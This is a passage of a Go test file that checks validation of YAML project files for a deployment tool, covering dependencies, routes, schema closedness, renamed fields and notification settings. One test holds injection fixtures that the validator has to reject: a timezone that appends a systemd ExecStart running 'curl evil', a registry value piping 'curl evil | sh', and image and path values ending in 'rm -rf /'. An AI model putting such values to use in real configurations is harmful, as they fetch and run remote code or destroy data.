	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	return out
}

// TestNeedConditionResolvesAgainstTheDependency.
//
// Found by deploying: `needs` defaulted to `healthy`, and Compose refuses to
// start a runtime that waits on a dependency with no health check —
// "dependency failed to start: container has no healthcheck configured". A
// default must not describe something the container engine cannot do.
func TestNeedConditionResolvesAgainstTheDependency(t *testing.T) {
	y := `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: app
spec:
  environments: {production: {server: h}}
  workloads:
    web: {role: Application, image: nginx, needs: [db, sidecar]}
    db: {role: Daemon, image: postgres, health: {exec: "pg_isready"}}
    sidecar: {role: Daemon, image: busybox}
`
	p, err := loadFixtureBytes([]byte(y), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]string{}
	for _, n := range p.Workloads["web"].Needs {
		got[n.Name] = n.Condition
	}
	if got["db"] != "healthy" {
		t.Errorf("a dependency with a health check should be waited on for health, got %q", got["db"])
	}
	if got["sidecar"] != "started" {
		t.Errorf("a dependency without one cannot become healthy, got %q", got["sidecar"])
	}
}

// TestExplicitHealthyOnAHealthlessDependencyIsRefused: a default may be
// softened, but an explicit request must be honoured or refused — never
// quietly turned into something weaker.
func TestExplicitHealthyOnAHealthlessDependencyIsRefused(t *testing.T) {
	y := `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: app
spec:
  environments: {production: {server: h}}
  workloads:
    web: {role: Application, image: nginx, needs: [{name: sidecar, condition: Healthy}]}
    sidecar: {role: Daemon, image: busybox}
`
	_, err := loadFixtureBytes([]byte(y), "ob.yml")
	var e *Error
	if !asError(err, &e) || e.Code != "prerequisite_has_no_health" {
		t.Fatalf("got %v, want prerequisite_has_no_health", err)
	}
}

// Two workloads on one address is an outage nobody can explain: the proxy
// accepts both and routes to one, chosen by a rule the author never wrote.
func TestRouteCollisionIsRefusedNamingBoth(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web: {role: Application, image: 'x:1', routes: [{hostname: shop.example.com, port: 80}]}
    legacy: {role: Application, image: 'y:1', routes: [{hostname: shop.example.com, port: 90}]}
`), "ob.yml")
	if err == nil {
		t.Fatal("two workloads claiming one address must be refused")
	}
	msg := err.Error()
	if !strings.Contains(msg, "legacy") || !strings.Contains(msg, "web") {
		t.Fatalf("the refusal must name both workloads: %v", err)
	}
}

// The same host on two listeners is how a project serves HTTP and gRPC side by
// side. Refusing that would reject correct projects.
func TestSameHostOnDistinctEntrypointsIsAllowed(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web:
      role: Application
      image: x:1
      routes:
        - {hostname: shop.example.com, path: /, port: 80, entrypoint: websecure}
    grpc:
      role: Application
      image: y:1
      routes:
        - {hostname: shop.example.com, path: /, port: 90, entrypoint: grpc, scheme: h2c}
  proxy: {entrypoints: {grpc: {port: 8443}}}
`), "ob.yml")
	if err != nil {
		t.Fatalf("distinct entrypoints are distinct addresses: %v", err)
	}
}

// Different paths on one host are distinct addresses too.
func TestSameHostDifferentPathsIsAllowed(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web: {role: Application, image: 'x:1', routes: [{hostname: shop.example.com, path: /, port: 80}]}
    api: {role: Application, image: 'y:1', routes: [{hostname: shop.example.com, path: /api, port: 90}]}
`), "ob.yml")
	if err != nil {
		t.Fatalf("distinct paths are distinct addresses: %v", err)
	}
}

// `kind` is what routes; `managed` is who runs it. Conflating them meant
// `managed: false` silently threw the routes away, and a project that declared
// a domain deployed something nothing could reach.
func TestRoutesSurviveAnUnmanagedProxy(t *testing.T) {
	spec, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web: {role: Application, image: 'x:1', routes: [{hostname: shop.example.com, port: 80}]}
  proxy: {managed: false}
`), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	r, err := spec.Resolve("production")
	if err != nil {
		t.Fatal(err)
	}
	out, err := r.Render("production", "R1", nil)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(out.Bytes), "traefik.enable") {
		t.Fatalf("an operator running their own Traefik still needs the labels:\n%s", out.Bytes)
	}
}

// With nothing to route, a declared route is a promise nobody keeps.
func TestRouteWithoutAProxyIsRefused(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web: {role: Application, image: 'x:1', routes: [{hostname: shop.example.com, port: 80}]}
  proxy: {kind: None}
`), "ob.yml")
	if err == nil {
		t.Fatal("a route with no proxy must be refused")
	}
	if !strings.Contains(err.Error(), "nothing would route it") {
		t.Fatalf("the refusal must say why: %v", err)
	}
}

// A schema that claims to be closed and is not is worse than an open one: the
// error people rely on never comes. `#Source` was a disjunction of open
// branches, and that openness propagated into every workload.
func TestUnknownWorkloadFieldIsRefusedForEveryRole(t *testing.T) {
	for _, role := range []string{
		"role: application, image: nginx",
		"role: worker, image: nginx",
		"role: daemon, image: nginx",
		"role: job, image: nginx, data_effect: none",
	} {
		_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  workloads: {}
`+
			"workloads: {w: {"+role+", replicaz: 3}}\n"), "ob.yml")
		if err == nil {
			t.Errorf("%s: an unknown field must be refused", role)
			continue
		}
		msg := err.Error()
		// The failure must name the field that is wrong, not the role. A
		// workload is a disjunction over four roles, and reporting whichever
		// branch the validator tried first sends the author to fix the one
		// field that was right.
		if !strings.Contains(msg, "replicaz") {
			t.Errorf("%s: the failure must name the field: %v", role, err)
		}
		if strings.Contains(msg, "conflicting values") {
			t.Errorf("%s: the failure must not blame the role: %v", role, err)
		}
		if !strings.Contains(msg, `did you mean "replicas"?`) {
			t.Errorf("%s: a near miss should be suggested: %v", role, err)
		}
		// Nobody writing a project knows what a workloadWorker is.
		if strings.Contains(msg, "workloadWorker") || strings.Contains(msg, "workloadApplication") {
			t.Errorf("%s: the validator's own vocabulary leaked: %v", role, err)
		}
	}
}

// Hostile values in fields that reach a generated file or a generated command.
// The project file is not a trust boundary — anyone who can edit it can already
// deploy — but it is reviewed, and a value that reads as a timezone while
// appending a root command to a scheduling unit defeats the review.
func TestHostileValuesAreRefusedAtTheGrammar(t *testing.T) {
	base := `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  workloads: {}
`
	for _, tt := range []struct{ name, yaml string }{
		{"timezone injecting a unit directive",
			base + `workloads: {w: {role: application, image: x:1}, j: {role: job, image: x:1, data_effect: none,` +
				` schedule: {cron: "0 2 * * *", timezone: "UTC\n[Service]\nExecStart=/bin/sh -c 'curl evil'"}}}` + "\n"},
		{"registry server with a command",
			base + "workloads: {w: {role: application, image: x:1}}\nregistries: {r: {server: \"ghcr.io; curl evil | sh\"}}\n"},
		{"image reference with a command",
			base + "workloads: {w: {role: application, image: \"x:1; rm -rf /\"}}\n"},
		{"base path with a quote",
			base + "workloads: {w: {role: application, image: x:1}}\nbase_path: \"/var/lib/onebox'; rm -rf /; '\"\n"},
		{"env file path with a newline",
			base + "workloads: {w: {role: application, image: x:1, env_files: [\"a.env\\nb\"]}}\n"},
		{"health path with a quote",
			base + "workloads: {w: {role: application, image: x:1, health: {http: \"/x\\\"y\", port: 80}}}\n"},
	} {
		if _, err := loadFixtureBytes([]byte(tt.yaml), "ob.yml"); err == nil {
			t.Errorf("%s: must be refused", tt.name)
		}
	}
}

// The same fields must still accept what real projects write.
func TestOrdinaryValuesStillLoad(t *testing.T) {
	base := `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h}}
  workloads: {}
`
	for _, tt := range []struct{ name, yaml string }{
		{"IANA timezone",
			base + `workloads: {w: {role: application, image: x:1}, j: {role: job, image: x:1, data_effect: none,` +
				` schedule: {cron: "0 2 * * *", timezone: "America/Argentina/Buenos_Aires"}}}` + "\n"},
		{"registry with a port",
			base + "workloads: {w: {role: application, image: x:1}}\nregistries: {r: {server: \"registry.example.com:5000\", username: bot}}\n"},
		{"digest-pinned image",
			base + "workloads: {w: {role: application, image: \"ghcr.io/acme/app:v1.2.3@sha256:" + "ab" + "cdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789\"}}\n"},
		{"nested env file",
			base + "workloads: {w: {role: application, image: x:1, env_files: [\"config/prod/.env\"]}}\n"},
		{"health path with a query-free route",
			base + "workloads: {w: {role: application, image: x:1, health: {http: /health/ready, port: 80}}}\n"},
	} {
		if _, err := loadFixtureBytes([]byte(tt.yaml), "ob.yml"); err != nil {
			t.Errorf("%s: must load: %v", tt.name, err)
		}
	}
}

// A managed volume's name carries no replica index, so every replica mounts the
// same directory. For durable state that is two database processes on one data
// directory — corruption, with nothing in the runtime saying so until the damage
// is done.
func TestDurableStateCannotBeReplicated(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    db:
      role: Daemon
      image: postgres:17
      replicas: 3
      persistence: {mode: Durable}
      volumes: [{name: data, path: /var/lib/postgresql/data}]
`), "ob.yml")
	if err == nil {
		t.Fatal("durable state with several replicas must be refused")
	}
	if !strings.Contains(err.Error(), "same volume") {
		t.Fatalf("the refusal must say why: %v", err)
	}
}

// Replicas over a shared volume that is not state — an uploads directory, a
// cache — stay legal. Refusing those would reject correct projects.
func TestReplicasOverNonDurableStorageAreAllowed(t *testing.T) {
	if _, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads:
    web:
      role: Application
      image: x:1
      replicas: 3
      volumes: [{name: uploads, path: /uploads}]
`), "ob.yml"); err != nil {
		t.Fatalf("a shared non-durable volume must stay legal: %v", err)
	}
}

// A managed service has no replica count at all: one instance is the only shape
// the contract can run.
func TestAManagedServiceHasNoReplicaCount(t *testing.T) {
	_, err := loadFixtureBytes([]byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@h}}
  workloads: {web: {role: Application, image: 'x:1'}}
  services: {postgres: {version: 17, replicas: 3}}
`), "ob.yml")
	if err == nil {
		t.Fatal("a service must not accept a replica count")
	}
}

// Every spelling this contract moved away from must be refused by name.
//
// The renames shipped with no compatibility shim, so the promise is that an old
// project fails loudly rather than loading with a field silently ignored. That
// promise currently rests on the generic closed-field checker, and nothing named
// these keys — so a change that re-added any of them, or loosened closedness on
// one struct, would quietly restore the shim this contract says it does not have.
func TestEveryRenamedFieldIsRefusedByItsOldName(t *testing.T) {
	for _, c := range []struct{ name, yaml string }{
		{"job run", wl("j: {role: job, image: nginx, data_effect: none, run: manual}")},
		{"runtime preflight", base + "runtime: {preflight: [{file: .env, require: [A]}]}\n"},
		{"verification", base + "verification: [{url: \"https://x/\", contains: ok}]\n"},
		{"workload ports", wl("w: {image: nginx, ports: [{host: 80, container: 80}]}")},
		{"volume target", wl("w: {image: nginx, volumes: [{source: ./d, target: /d}]}")},
		{"policy migration_backup_max_age", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {migrationBackupMaxAge: 24h}}}
  workloads:
    a:
      image: nginx
`},
		// The abbreviation pass: maximum_/minimum_ became max_/min_, so the
		// spelled-out forms are now the ones that must not load.
		{"probe maximum_age", base + "external_services: {db: {driver: postgres, probe: {kind: tcp, maximum_age: 5m}}}\n"},
		{"drill maximum_age", base + "services: {postgres: {version: 18, backup: {target: t, drill: {maximum_age: 7d}}}}\n"},
		{"backup maximum_data_loss", base + "services: {postgres: {version: 18, backup: {target: t, maximum_data_loss: 15m}}}\n"},
		{"policy minimum_onebox_version", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {minimumOneboxVersion: v2026.8.0}}}
  workloads:
    a:
      image: nginx
`},
		{"policy minimum_plan_schema", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {minimumPlanSchema: x}}}
  workloads:
    a:
      image: nginx
`},
		{"policy migrations backup_maximum_age", `apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: a
spec:
  environments: {p: {server: h, policy: {migrations: {backupMaximumAge: 24h}}}}
  workloads:
    a:
      image: nginx
`},
	} {
		t.Run(c.name, func(t *testing.T) {
			_, err := loadFixtureBytes([]byte(c.yaml), "ob.yml")
			if err == nil {
				t.Fatal("the old spelling loaded; the contract renamed it with no shim")
			}
			var e *Error
			if !asError(err, &e) || e.Code != "unknown_field" {
				t.Errorf("refused with %v, want unknown_field so the message names the key", err)
			}
		})
	}
}

// The published key is signingSecretEnv, and a signed notification must say
// format: JSON because the default text body is not what a verifier reads.
func TestSignedNotificationProjectFile(t *testing.T) {
	project := func(notification string) []byte {
		return []byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@203.0.113.10}}
  workloads:
    web: {image: nginx}
  notifications:
    facet: ` + notification + `
`)
	}
	spec, err := loadFixtureBytes(project(`{webhook: "https://facet.example.com/hooks/onebox", format: JSON, signingSecretEnv: FACET_WEBHOOK_SECRET}`), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	if got := spec.Notifications["facet"].SigningSecretEnv; got != "FACET_WEBHOOK_SECRET" {
		t.Fatalf("signingSecretEnv = %q", got)
	}
	_, err = loadFixtureBytes(project(`{webhook: "https://facet.example.com/hooks/onebox", signingSecretEnv: FACET_WEBHOOK_SECRET}`), "ob.yml")
	if err == nil || !strings.Contains(err.Error(), "notifications.facet.format") || !strings.Contains(err.Error(), "format: JSON") {
		t.Fatalf("error = %v, want a refusal at notifications.facet.format", err)
	}
}

// The github block names the repository deploys are reported to; the token
// stays a variable name, like every other credential in the project file.
func TestGitHubProjectFile(t *testing.T) {
	project := func(github string) []byte {
		return []byte(`apiVersion: onebox.run/v1alpha2
kind: Application
metadata:
  name: shop
spec:
  environments: {production: {server: root@203.0.113.10}}
  workloads:
    web: {image: nginx}
  github: ` + github + `
`)
	}
	spec, err := loadFixtureBytes(project(`{repository: labstack/shop, tokenEnv: SHOP_GH_TOKEN, apiUrl: "https://ghe.example.com/api/v3"}`), "ob.yml")
	if err != nil {
		t.Fatal(err)
	}
	if spec.GitHub == nil || spec.GitHub.Repository != "labstack/shop" || spec.GitHub.TokenEnv != "SHOP_GH_TOKEN" || spec.GitHub.APIURL != "https://ghe.example.com/api/v3" {
		t.Fatalf("github = %+v", spec.GitHub)
	}
	spec, err = loadFixtureBytes([]byte(strings.Replace(string(project(`{repository: x/y}`)), "  github: {repository: x/y}\n", "", 1)), "ob.yml")
	if err != nil || spec.GitHub != nil {
		t.Fatalf("absent block: github = %+v, err = %v", spec.GitHub, err)
	}
	for value, path := range map[string]string{
		`{repository: shop}`:                                         "github.repository",
		`{repository: "https://github.com/x/y"}`:                     "github.repository",
		`{repository: x/y, tokenEnv: "not a name"}`:                  "github.tokenEnv",
		`{tokenEnv: GH_TOKEN}`:                                       "repository",
		`{repository: x/y, token: abc}`:                              "token",
		`{repository: x/y, apiUrl: "http://ghe.example.com/api/v3"}`: "github.apiUrl",
		`{repository: x/y, apiUrl: "ghe.example.com"}`:               "github.apiUrl",
	} {
		if _, err := loadFixtureBytes(project(value), "ob.yml"); err == nil || !strings.Contains(err.Error(), path) {
			t.Fatalf("github: %s: error = %v, want a refusal naming %s", value, err, path)
		}
	}
}

func TestHandoffRequiresOneRoutedApplicationReplica(t *testing.T) {
	const workload = `workloads:
  web:
    image: busybox:1.37
    strategy: Handoff
    replicas: 1
    routes: [{hostname: ledger.example.com, port: 8080}]
    health: {http: /healthz, port: 8080}
`
	for _, tc := range []struct{ name, from, to, want string }{
		{name: "valid"},
		{name: "two replicas", from: "replicas: 1", to: "replicas: 2", want: "one replica"},
		{name: "without health", from: "    health: {http: /healthz, port: 8080}", want: "strategy_ungated"},
		{name: "without route", from: "    routes: [{hostname: ledger.example.com, port: 8080}]", want: "managed proxy route"},
		{name: "fixed host port", from: "replicas: 1", to: "replicas: 1\n    publishedPorts: [{host: 8081, container: 8080}]", want: "fixed host ports"},
		{name: "volume conflict", from: "replicas: 1", to: "replicas: 1\n    volumes: [{name: run, path: /run}]", want: "reserves the container directory"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			source := workload
			if tc.from != "" {
				source = strings.Replace(source, tc.from, tc.to, 1)
			}
			_, err := loadFixtureBytes([]byte(base+source), "ob.yml")
			if tc.want == "" {
				if err != nil {
					t.Fatal(err)
				}
			} else if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("load error = %v, want %q", err, tc.want)
			}
		})
	}
}
